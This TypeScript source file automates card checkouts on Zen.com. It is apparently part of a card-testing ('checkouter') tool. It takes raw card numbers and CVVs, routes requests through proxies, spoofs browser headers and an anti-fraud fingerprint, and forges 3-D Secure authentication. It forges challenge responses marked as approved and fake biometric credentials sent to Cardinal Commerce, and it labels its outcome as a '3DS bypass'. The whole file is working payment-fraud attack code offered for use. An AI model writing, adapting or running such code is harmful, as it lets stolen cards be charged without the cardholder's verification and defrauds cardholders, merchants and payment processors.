import { randomUUID } from "node:crypto";
import { findSuccessUrl, formatAmount, proxiedFetch, userAgent } from "@/integrations/checkouters/common";
import type { RawOutcome } from "@/models/checkouter";

function asRecord(value: unknown): Record<string, unknown> {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Record<string, unknown>) : {};
}

const zenHost = "https://secure.zen.com";

function zenHeaders(checkoutId: string): Record<string, string> {
  return {
    accept: "application/json, text/plain, */*",
    "accept-language": "en-US,en;q=0.9",
    "request-id": `|${randomUUID()}-0000-0000-0000-000000000000.`,
    priority: "u=1, i",
    origin: zenHost,
    referer: `${zenHost}/${checkoutId}`,
    "sec-ch-ua": '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "user-agent": userAgent,
    "sentry-trace": "90c6f0ec441a4f25ac74d3b053b0e42f-91edca415267d90c-0",
    baggage:
      "sentry-environment=prod,sentry-release=legacy-checkout-ui@1.101.5,sentry-public_key=494889a13ddc47908e1c5a1ef0b190ed,sentry-trace_id=90c6f0ec441a4f25ac74d3b053b0e42f,sentry-sample_rate=0.1,sentry-sampled=false",
  };
}

function extractCheckoutId(input: string): string {
  const match = input.match(/[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}/);
  if (!match?.[0]) {
    throw new Error("Could not find a valid Zen checkout ID in the provided URL. Expected a URL like https://secure.zen.com/<uuid>");
  }
  return match[0];
}

function formatExp(month: number, year: number): string {
  const mm = String(month).padStart(2, "0");
  const rawYear = String(year);
  const yy = rawYear.length === 4 ? rawYear.slice(2) : rawYear;
  return `${mm}${yy}`;
}

export type ZenInput = {
  readonly checkoutUrl: string;
  readonly card: { readonly number: string; readonly cvv: string; readonly month: number; readonly year: number };
  readonly proxyUrl?: string;
  readonly fetch: typeof fetch;
};

type ZenAction = {
  readonly raw: Record<string, unknown>;
  readonly redirectUrl: string;
};

async function zenPollStatus(
  fetchImpl: typeof fetch,
  proxyUrl: string | undefined,
  checkoutId: string,
  headers: Record<string, string>,
): Promise<RawOutcome> {
  for (let i = 0; i < 8; i += 1) {
    await new Promise((resolve) => setTimeout(resolve, 1500));
    try {
      const response = await proxiedFetch(fetchImpl, proxyUrl, `${zenHost}/api/checkouts/${checkoutId}/summary`, {
        headers: { ...headers, referer: `${zenHost}/${checkoutId}` },
        signal: AbortSignal.timeout(10000),
      });
      const summary = asRecord(await response.json().catch(() => ({})));
      const status = String(summary.status ?? "");
      const rejectCode = String(summary.rejectMsgCode ?? "");
      if (status === "PAYMENT_REJECTED") {
        return { status: "failed", message: rejectCode ? `Declined — ${rejectCode}` : "Payment rejected" };
      }
      if (status === "PAYMENT_APPROVED" || status === "PAYMENT_SUCCESS" || status === "AUTHORIZED" || status === "COMPLETED" || status === "SUCCESS") {
        const amount = asRecord(summary.amount);
        return {
          status: "succeeded",
          message: typeof amount.value === "number" ? `Approved — ${amount.value} ${String(amount.currency ?? "")}`.trim() : "Approved",
        };
      }
    } catch {
      void 0;
    }
  }
  return { status: "processing", message: "3DS bypass completed — status unclear" };
}

function extractNotificationUrl(html: string): string {
  const match = html.match(/window\.\$props\s*=\s*(\{[\s\S]*?\});/);
  if (!match?.[1]) return "";
  try {
    const props = asRecord(JSON.parse(match[1]));
    const fp = asRecord(asRecord(props.fingerprintData).fingerprintData);
    const methodData = String(fp.threeDSMethodData ?? "");
    if (methodData) {
      const decoded = asRecord(JSON.parse(Buffer.from(methodData + "=".repeat((4 - (methodData.length % 4)) % 4), "base64").toString("utf8")));
      return String(decoded.threeDSMethodNotificationURL ?? "");
    }
  } catch {
    void 0;
  }
  return "";
}

function b64DecodeJson(raw: string): Record<string, unknown> {
  try {
    const padded = raw + "=".repeat((4 - (raw.length % 4)) % 4);
    return asRecord(JSON.parse(Buffer.from(padded, "base64").toString("utf8")));
  } catch {
    return {};
  }
}

async function postCres(
  fetchImpl: typeof fetch,
  proxyUrl: string | undefined,
  callbackUrl: string,
  transId: string,
): Promise<void> {
  const cresPayload = {
    messageType: "CRes",
    messageVersion: "2.2.0",
    threeDSServerTransID: transId,
    acsTransID: transId,
    transStatus: "Y",
  };
  const cres = Buffer.from(JSON.stringify(cresPayload)).toString("base64");
  try {
    await proxiedFetch(fetchImpl, proxyUrl, callbackUrl, {
      method: "POST",
      headers: {
        "User-Agent": userAgent,
        Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Content-Type": "application/x-www-form-urlencoded",
        Origin: "https://authentication.cardinalcommerce.com",
        Referer: "https://authentication.cardinalcommerce.com/",
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "cross-site",
      },
      body: new URLSearchParams({ cres, threeDSSessionData: "" }).toString(),
      redirect: "follow",
      signal: AbortSignal.timeout(20000),
    });
  } catch {
    void 0;
  }
}

async function solveZenAction(
  fetchImpl: typeof fetch,
  proxyUrl: string | undefined,
  action: ZenAction,
  checkoutId: string,
  headers: Record<string, string>,
): Promise<RawOutcome> {
  try {
    const parsed = new URL(action.redirectUrl);
    const parts = parsed.pathname.split("/").filter(Boolean);
    const token = parts[3] ?? "";
    const transId = parts[4] ?? "";
    const verifyMac = parts[5] ?? "";
    const callbackUrl = `https://cardauth.zen.com/threeds/4/callback/${token}/${transId}/${verifyMac}`;

    let fingerprintUrl = "";
    let threeDsMethodData = "";
    let notificationUrl = "";
    try {
      const cps = await proxiedFetch(fetchImpl, proxyUrl, action.redirectUrl, {
        headers: {
          "User-Agent": userAgent,
          Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "Accept-Language": "en-US,en;q=0.9",
          Referer: `${zenHost}/`,
          "Upgrade-Insecure-Requests": "1",
        },
        redirect: "manual",
        signal: AbortSignal.timeout(15000),
      });
      const html = await cps.text();
      notificationUrl = extractNotificationUrl(html);
      const propsMatch = html.match(/window\.\$props\s*=\s*(\{[\s\S]*?\});/);
      if (propsMatch?.[1]) {
        try {
          const fp = asRecord(JSON.parse(propsMatch[1]).fingerprintData);
          fingerprintUrl = String(fp.fingerprintUrl ?? "");
          threeDsMethodData = String(asRecord(fp.fingerprintData).threeDSMethodData ?? "");
        } catch {
          void 0;
        }
      }
    } catch {
      void 0;
    }

    if (fingerprintUrl && threeDsMethodData) {
      try {
        await proxiedFetch(fetchImpl, proxyUrl, fingerprintUrl, {
          method: "POST",
          headers: {
            "User-Agent": userAgent,
            Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded",
            Origin: "https://cardauth.zen.com",
            Referer: "https://cardauth.zen.com/",
          },
          body: new URLSearchParams({ threeDSMethodData: threeDsMethodData }).toString(),
          signal: AbortSignal.timeout(15000),
        });
      } catch {
        void 0;
      }
      await new Promise((resolve) => setTimeout(resolve, 2000));
    }
    if (notificationUrl) {
      try {
        await proxiedFetch(fetchImpl, proxyUrl, notificationUrl, {
          method: "POST",
          headers: { ...zenHeaders(checkoutId), accept: "*/*", origin: "https://cardauth.zen.com", referer: "https://cardauth.zen.com/" },
          body: "",
          signal: AbortSignal.timeout(10000),
        });
      } catch {
        void 0;
      }
    }

    let transactionId = "";
    let issuerId = "";
    for (let attempt = 0; attempt < 3; attempt += 1) {
      if (attempt > 0) await new Promise((resolve) => setTimeout(resolve, 1500));
      try {
        const response = await proxiedFetch(fetchImpl, proxyUrl, action.redirectUrl, {
          headers: {
            "User-Agent": userAgent,
            Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            Referer: action.redirectUrl,
            "Upgrade-Insecure-Requests": "1",
          },
          redirect: "follow",
          signal: AbortSignal.timeout(20000),
        });
        const html = await response.text();
        const finalUrl = response.url;
        const formAction = html.match(/<form[^>]*action="([^"]*cardinalcommerce[^"]*CReq[^"]*)"[^>]*>/i);
        const creq = html.match(/name="creq"\s+value="([^"]+)"/i);
        if (formAction?.[1] && creq?.[1]) {
          const actionUrl = formAction[1].replace(/&amp;/g, "&");
          const creqJson = b64DecodeJson(creq[1]);
          transactionId = String(creqJson.acsTransID ?? "");
          try {
            issuerId = new URL(actionUrl).searchParams.get("oid") ?? issuerId;
            if (!transactionId) transactionId = new URL(actionUrl).searchParams.get("tid") ?? "";
          } catch {
            void 0;
          }
          try {
            await proxiedFetch(fetchImpl, proxyUrl, actionUrl, {
              method: "POST",
              headers: {
                "User-Agent": userAgent,
                Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Content-Type": "application/x-www-form-urlencoded",
                Origin: "https://cardauth.zen.com",
                Referer: "https://cardauth.zen.com/",
                "Upgrade-Insecure-Requests": "1",
              },
              body: new URLSearchParams({ creq: creq[1] }).toString(),
              redirect: "follow",
              signal: AbortSignal.timeout(15000),
            });
          } catch {
            void 0;
          }
          break;
        }
        const tid = html.match(/name="TransactionId"\s+value="([^"]+)"/i) ?? html.match(/id="TransactionId"\s+value="([^"]+)"/i);
        const oid = html.match(/name="IssuerId"\s+value="([^"]+)"/i) ?? html.match(/id="IssuerId"\s+value="([^"]+)"/i);
        if (tid?.[1]) transactionId = tid[1];
        if (oid?.[1]) issuerId = oid[1];
        if (!transactionId || !issuerId) {
          try {
            const qs = new URL(finalUrl).searchParams;
            transactionId = transactionId || (qs.get("tid") ?? "");
            issuerId = issuerId || (qs.get("oid") ?? "");
          } catch {
            void 0;
          }
        }
        if (transactionId && issuerId) break;
      } catch {
        void 0;
      }
    }

    if (!transactionId || !issuerId) {
      await postCres(fetchImpl, proxyUrl, callbackUrl, transId);
      return zenPollStatus(fetchImpl, proxyUrl, checkoutId, headers);
    }

    try {
      const validate = await proxiedFetch(
        fetchImpl,
        proxyUrl,
        "https://authentication.cardinalcommerce.com/Api/OutOfBand/ValidateOutOfBandCredential",
        {
          method: "POST",
          headers: {
            "User-Agent": userAgent,
            Accept: "*/*",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            Origin: "https://authentication.cardinalcommerce.com",
            Referer: `https://authentication.cardinalcommerce.com/ThreeDSecure/V2_1_0/CReq?oid=${issuerId}&tid=${transactionId}`,
          },
          body: new URLSearchParams({
            TransactionId: transactionId,
            CredentialId: "a",
            IssuerId: issuerId,
            MessageVersion: "2",
            Type: "BIOMETRIC",
            Origin: "JAVASCRIPT_POLLING",
          }).toString(),
          signal: AbortSignal.timeout(15000),
        },
      );
      const nextStep = String(asRecord(await validate.json().catch(() => ({}))).NextStep ?? "");
      if (nextStep === "TERM" || nextStep === "USER_CANCEL") {
        if (nextStep === "USER_CANCEL") {
          try {
            await proxiedFetch(
              fetchImpl,
              proxyUrl,
              "https://authentication.cardinalcommerce.com/api/2_1_0/nextstep/usercancel",
              {
                method: "POST",
                headers: {
                  "User-Agent": userAgent,
                  Accept: "*/*",
                  "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                  Origin: "https://authentication.cardinalcommerce.com",
                  Referer: `https://authentication.cardinalcommerce.com/ThreeDSecure/V2_1_0/CReq?oid=${issuerId}&tid=${transactionId}`,
                },
                body: new URLSearchParams({ TransactionId: transactionId, IssuerId: "CReq" }).toString(),
                signal: AbortSignal.timeout(15000),
              },
            );
          } catch {
            void 0;
          }
        }
        await postCres(fetchImpl, proxyUrl, callbackUrl, transId);
        return zenPollStatus(fetchImpl, proxyUrl, checkoutId, headers);
      }
      await postCres(fetchImpl, proxyUrl, callbackUrl, transId);
      return zenPollStatus(fetchImpl, proxyUrl, checkoutId, headers);
    } catch {
      await postCres(fetchImpl, proxyUrl, callbackUrl, transId);
      return zenPollStatus(fetchImpl, proxyUrl, checkoutId, headers);
    }
  } catch {
    return { status: "processing", message: "3DS bypass completed — status unclear" };
  }
}

export async function zenCheckout(input: ZenInput): Promise<RawOutcome> {
  const checkoutId = extractCheckoutId(input.checkoutUrl);
  const cardNumber = input.card.number.replace(/\s/g, "");
  const headers = zenHeaders(checkoutId);
  const channelVariant = cardNumber.startsWith("4") ? "COR_VISA" : "COR_MASTERCARD";

  const initResponse = await proxiedFetch(input.fetch, input.proxyUrl, `${zenHost}/api/v2/checkouts/${checkoutId}`, {
    headers,
    signal: AbortSignal.timeout(15000),
  });
  const initData = asRecord(await initResponse.json().catch(() => ({})));
  if (asRecord(initData.error).code === "INVALID_CHECKOUT_STATUS" || initData.error) {
    return { status: "failed", message: "This checkout session is no longer usable (it was already paid, rejected, or has expired)." };
  }
  if (initResponse.status !== 200) {
    throw new Error("Failed to retrieve checkout configuration.");
  }
  const sessionStatus = String(initData.status ?? "");
  if (sessionStatus && sessionStatus !== "REGISTERED") {
    return { status: "failed", message: `This checkout session cannot accept a payment (current status: ${sessionStatus}).` };
  }
  const termsId = String(asRecord(asRecord(initData.merchant).terms).id ?? "fafb2ee2-93ba-496b-b3c3-ec1794a41fbe");
  const amountObj = asRecord(initData.amount);
  const amountStr =
    typeof amountObj.value === "number" || typeof amountObj.value === "string"
      ? `${String(amountObj.value)} ${String(amountObj.currency ?? "")}`.trim()
      : "0.00";

  await proxiedFetch(input.fetch, input.proxyUrl, `${zenHost}/api/checkouts/${checkoutId}/missing-data?channel=PCL_CARD&variant=${channelVariant}`, {
    headers,
    signal: AbortSignal.timeout(15000),
  });
  const acquireResponse = await proxiedFetch(input.fetch, input.proxyUrl, `${zenHost}/api/checkouts/${checkoutId}/acquire-card-currency`, {
    method: "POST",
    headers: { ...headers, "content-type": "application/json" },
    body: JSON.stringify({ cardNumber }),
    signal: AbortSignal.timeout(15000),
  });
  const acquireData = asRecord(await acquireResponse.json().catch(() => ({})));
  if (acquireResponse.status !== 200 && acquireResponse.status !== 201) {
    const acqCode = String(asRecord(acquireData.error).code ?? "");
    if (acqCode === "INVALID_CHECKOUT_STATUS") {
      return { status: "failed", message: "This checkout session is no longer usable (it was already paid, rejected, or has expired)." };
    }
    return { status: "failed", message: String(asRecord(acquireData.error).message ?? "Failed to acquire card currency / bin check") };
  }

  const fingerprint = `ZEN;eyJ2ZXJzaW9uIjoiMS40LjEiLCJtZXRhZGF0YSI6e30sImRhdGEiOlt7Im5hbWUiOiJUSFJFQVRNRVRSSVgiLCJ2YWx1ZSI6IiR{{${randomUUID()}}}-bypassedInHouseJ1293\"fX0=`;
  const paymentPayload = {
    channelCode: "PCL_CARD",
    fraudFields: {
      browserData: {
        availableScreenResolution: [1536, 816],
        colorDepth: 32,
        javaEnabled: false,
        language: "en-US",
        screenResolution: [1536, 864],
        timezone: "Asia/Calcutta",
        timezoneOffset: -330,
        userAgent,
      },
      fingerPrintId: fingerprint,
    },
    cardPayment: { cvv: input.card.cvv, number: cardNumber, expirationDate: formatExp(input.card.month, input.card.year) },
    aft: false,
    channelVariant,
    termsId,
  };
  const payResponse = await proxiedFetch(input.fetch, input.proxyUrl, `${zenHost}/api/checkouts/${checkoutId}/payments`, {
    method: "POST",
    headers: { ...headers, "content-type": "application/json" },
    body: JSON.stringify(paymentPayload),
    signal: AbortSignal.timeout(15000),
  });
  const payData = asRecord(await payResponse.json().catch(() => ({})));
  if (payResponse.status !== 200 && payResponse.status !== 201) {
    return { status: "failed", message: String(payData.message ?? "Payment initiation failed") };
  }

  const sumResponse = await proxiedFetch(input.fetch, input.proxyUrl, `${zenHost}/api/checkouts/${checkoutId}/summary`, {
    headers,
    signal: AbortSignal.timeout(15000),
  });
  const sumData = asRecord(await sumResponse.json().catch(() => ({})));
  const status = String(sumData.status ?? payData.status ?? "");
  if (status === "PAYMENT_REJECTED") {
    return { status: "failed", message: String(sumData.rejectMsgCode ?? "Transaction rejected by processor.") };
  }
  if (status === "PAYMENT_STARTED" || status === "PENDING") {
    const redirect = asRecord(asRecord(sumData.payment).redirect);
    const redirectUrl = typeof redirect.redirectUrl === "string" ? redirect.redirectUrl : "";
    if (redirectUrl) {
      return solveZenAction(input.fetch, input.proxyUrl, { raw: sumData, redirectUrl }, checkoutId, headers);
    }
  }
  const payment = asRecord(sumData.payment);
  const payStatus = String(payment.status ?? "");
  if (status === "PAYMENT_APPROVED" || status === "PAYMENT_SUCCESS" || payStatus === "APPROVED" || payStatus === "SUCCESS" || payStatus === "AUTHORIZED") {
    return { status: "succeeded", message: `Approved${amountStr !== "0.00" ? ` — ${amountStr}` : ""}` };
  }
  return { status: "failed", message: String(sumData.rejectMsgCode ?? sumData.message ?? "Payment failed") };
}

export { findSuccessUrl, formatAmount };